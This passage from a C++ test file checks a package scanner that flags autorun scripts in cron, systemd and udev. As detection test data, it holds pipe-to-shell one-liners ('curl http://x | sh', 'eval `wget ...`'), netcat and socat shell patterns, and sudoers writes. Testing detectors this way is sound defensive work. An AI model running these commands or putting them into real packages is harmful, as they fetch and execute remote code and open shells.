  b.file("./usr/lib/systemd/system/b.service",
         "[Service]\nExecStart=/bin/sh -c '[ -z \"$MODULE\" ] || /sbin/modprobe $MODULE'\n"
         "ExecStartPost=/usr/bin/curl -fsS http://localhost:8080/health\n");
  b.file("./usr/lib/a/update",
         "#!/bin/sh\nset -e\nt=$(mktemp)\nwget -q -O \"$t\" https://example.org/list\n"
         "eval \"$(cat /etc/default/a)\"\nmv \"$t\" /var/lib/a/list\nsystemctl try-restart a\n",
         0755);
  b.file("./etc/cron.daily/a",
         "#!/bin/sh\ntest -x /usr/lib/a/update || exit 0\n/usr/lib/a/update\n", 0755);
  b.file("./etc/logrotate.d/a",
         "/var/log/a/*.log {\n daily\n postrotate\n  if [ -d /run/systemd/system ]; then \\\n"
         "   run-parts /etc/logrotate.d/httpd-prerotate; \\\n  fi; \\\n  invoke-rc.d a rotate "
         ">/dev/null 2>&1\n endscript\n}\n");
  b.file("./usr/lib/udev/rules.d/60-a.rules",
         "ACTION==\"add\", SUBSYSTEM==\"usb\", RUN+=\"/usr/lib/udev/a-helper $env{DEVNAME}\"\n");
  b.file("./etc/profile.d/a.sh", "if [ -n \"$BASH\" ]; then export A=1; fi\n");
  b.file("./etc/modprobe.d/a.conf", "blacklist pcspkr\noptions snd slots=a\n");
  b.file("./etc/init.d/README", "Text, not a script ((\n", 0644);
  const autorun::ScanResult r = scan(b);
  INFO(dump(r));
  CHECK(r.issues.empty());
  CHECK(r.unread.empty());
  CHECK(r.files == 8);
}

TEST_CASE("Other languages are listed, not judged", "[autorun][scan]") {
  Phase4Manifest b;
  b.file("./usr/lib/systemd/system/t.service", unit("/usr/bin/t-daemon --fg"));
  b.file("./usr/bin/t-daemon", "#!/usr/bin/python3\nimport urllib.request\nrun()\n", 0755);
  b.file("./etc/profile.d/t.csh", "if ( $?prompt ) then\n");
  b.file("./etc/cron.daily/t", "#!/bin/sh\nif then ((\n", 0755);
  const autorun::ScanResult r = scan(b);
  INFO(dump(r));
  CHECK(r.issues.empty());
  std::set<std::string> reasons;
  for (const autorun::UnreadFile& u : r.unread) {
    reasons.insert(u.reason);
  }
  CHECK(reasons ==
        std::set<std::string>{"python3 script", "csh script", "shell syntax not supported"});
}

TEST_CASE("The scan is bounded and says so", "[autorun][scan][limits]") {
  const auto many = [](int n) {
    Phase4Manifest b;
    for (int i = 0; i < n; ++i) {
      b.file("./etc/cron.daily/t" + std::to_string(i), "#!/bin/sh\ntrue\n", 0755);
    }
    return b;
  };
  Phase4Manifest few = many(20);
  CHECK(scan(few, 20).issues.empty());
  const autorun::ScanResult r = scan(few, 19);
  REQUIRE(r.issues.size() == 1);
  CHECK(r.issues[0].kind == IssueKind::TooMuch);
  CHECK(r.issues[0].severity == Severity::High);
  CHECK(r.files == 19);
  CHECK(worst(scan(few, 2048, 100)) == Severity::High);
  // Critical findings are kept whatever their position.
  Phase4Manifest b;
  std::string noisy = "#!/bin/sh\n";
  for (int i = 0; i < 60; ++i) {
    noisy += "echo " + std::to_string(i) + " > /etc/sudoers.d/x" + std::to_string(i) + "\n";
  }
  for (int i = 0; i < 40; ++i) {
    b.file("./etc/cron.daily/a" + std::to_string(i), noisy, 0755);
  }
  b.file("./etc/cron.daily/z", "#!/bin/sh\n" + kDownload + "\n", 0755);
  CHECK(worst(scan(b)) == Severity::Critical);
  // Links that lead nowhere or in circles.
  Phase4Manifest loop;
  loop.link("./etc/cron.daily/a", "b");
  loop.link("./etc/cron.daily/b", "a");
  loop.link("./etc/systemd/system/x.service", "/dev/null");
  loop.file("./etc/cron.d/t", "* * * * * root /etc/cron.daily/a /etc/cron.daily/b/c\n");
  CHECK(scan(loop).issues.empty());
}

TEST_CASE("Text checks for code no parser accepts", "[autorun][text]") {
  for (const char* yes :
       {"curl -s http://x | sh", "x = 'curl -fsSL http://x | sudo bash -s --'",
        "os.system(\"wget -qO- http://x|/bin/dash\")", "bash -c \"$(curl -fsSL http://x)\"",
        "eval `wget -qO- http://x`", "bash <(curl http://x)", "source <(/usr/bin/curl x)",
        "c\"\"url x \\\n | s\\h", "true\n  curl x | tee y | zsh"}) {
    INFO(yes);
    CHECK(packguard::analyzers::download_to_shell(yes).has_value());
    CHECK(packguard::analyzers::download_mention(yes).has_value());
  }
  for (const char* no :
       {"# curl x | sh", "  // curl x | sh", "curl -s x | sha256sum", "libcurl x | sh",
        "curl x || sh", "import pycurl", "ls | shuf", "v=$(curl http://x)", "echo curl", ""}) {
    INFO(no);
    CHECK_FALSE(packguard::analyzers::download_to_shell(no).has_value());
  }
  CHECK(packguard::analyzers::download_mention("socat - tcp:x:1") == "socat");
  CHECK(packguard::analyzers::download_mention("base64 -d x > y") == "base64 -d");
  CHECK(packguard::analyzers::download_mention("nc -l -e sh 1") == "nc -e");
  CHECK_FALSE(packguard::analyzers::download_mention("rsync -e ssh a b").has_value());
  CHECK_FALSE(packguard::analyzers::download_mention("concat a b; sync -e").has_value());
}

// --- As findings of the filesystem analyzer ------------------------------------------------------

namespace {

std::vector<Finding> findings(Phase4Manifest& b) {
  const ingestion::PackageManifest& m = b.done();
  MemoryBlobSource blobs(b.blobs);
  FsAnalysisOptions options;
  options.rules = &packguard::test::default_rules();
  auto r = analyze_filesystem(m, blobs, options);
  REQUIRE(r.has_value());
  for (const Finding& f : r->findings) {
    INFO(f.evidence);
    CHECK(validate_finding(f).has_value());
    CHECK(f.rule_id == kRuleFsSensitivePath);
    CHECK(f.category == Category::Filesystem);
  }
  return std::move(r->findings);
}

}  // namespace

TEST_CASE("FS-PATH-001 names the file that holds the code", "[autorun][fs][path]") {
  Phase4Manifest b;
  b.file("./usr/lib/systemd/system/t.service", unit("/usr/lib/t/run"));
  b.file("./usr/lib/t/run", "#!/bin/sh\n" + kDownload + "\n", 0755);
  const Finding f = only_rule(findings(b), kRuleFsSensitivePath);
  CHECK(f.severity == Severity::Critical);
  // Pinned to the script, so an allowlist entry expires when the script changes.
  CHECK(f.artifact_path == "data/usr/lib/t/run");
  CHECK(f.artifact_sha256 == *b.m.entries[1].sha256);
  CHECK(f.location->line == 2);
  CHECK(f.evidence.ends_with(" [run by systemd unit /usr/lib/systemd/system/t.service]"));
  CHECK(contains(f.evidence, "script executes what it downloads (AST-NET-001): "));
}

TEST_CASE("FS-PATH-001 reports a job once, and unread files in one note", "[autorun][fs][path]") {
  // The text search of 1.0.0 still catches what the analysis does not judge.
  Phase4Manifest b;
  b.file("./etc/cron.d/a", "* * * * * root " + kDownload + "\n");
  b.file("./etc/cron.d/packguard-fixture",
         "* * * * * root wget -O /var/lib/x http://192.0.2.1/x\n");
  std::map<std::string, std::string> got;
  for (const Finding& f : findings(b)) {
    CHECK(f.severity == Severity::Critical);
    CHECK(got.emplace(f.artifact_path, f.evidence).second);
  }
  REQUIRE(got.size() == 2);
  CHECK(contains(got.at("data/etc/cron.d/a"), "cron job executes what it downloads"));
  CHECK(contains(got.at("data/etc/cron.d/packguard-fixture"), "downloads or pipes code ('wget')"));

  Phase4Manifest u;
  for (int i = 0; i < 7; ++i) {
    u.file("./etc/cron.daily/packguard-fixture-" + std::to_string(i), "#!/usr/bin/python3\nx()\n",
           0755);
  }
  const Finding note = only_rule(findings(u), kRuleFsSensitivePath);
  CHECK(note.severity == Severity::Info);
  CHECK(contains(note.evidence, "7 files that the system runs were not analysed: "));
  CHECK(contains(note.evidence, "(python3 script, cron job)"));
  CHECK(contains(note.evidence, "; and 2 more"));
  CHECK(note.artifact_sha256 == *u.m.entries[0].sha256);
}

TEST_CASE("A blob that does not match the manifest aborts the scan", "[autorun][fs]") {
  Phase4Manifest b;
  b.file("./etc/cron.daily/packguard-fixture", "#!/bin/sh\ntrue\n", 0755);
  const ingestion::PackageManifest& m = b.done();
  b.blobs[0] = "#!/bin/sh\nfals\n";
  MemoryBlobSource blobs(b.blobs);
  const auto r = analyze_filesystem(m, blobs, FsAnalysisOptions{});
  REQUIRE_FALSE(r.has_value());
  CHECK(r.error().code == ErrorCode::InternalProtocol);
}
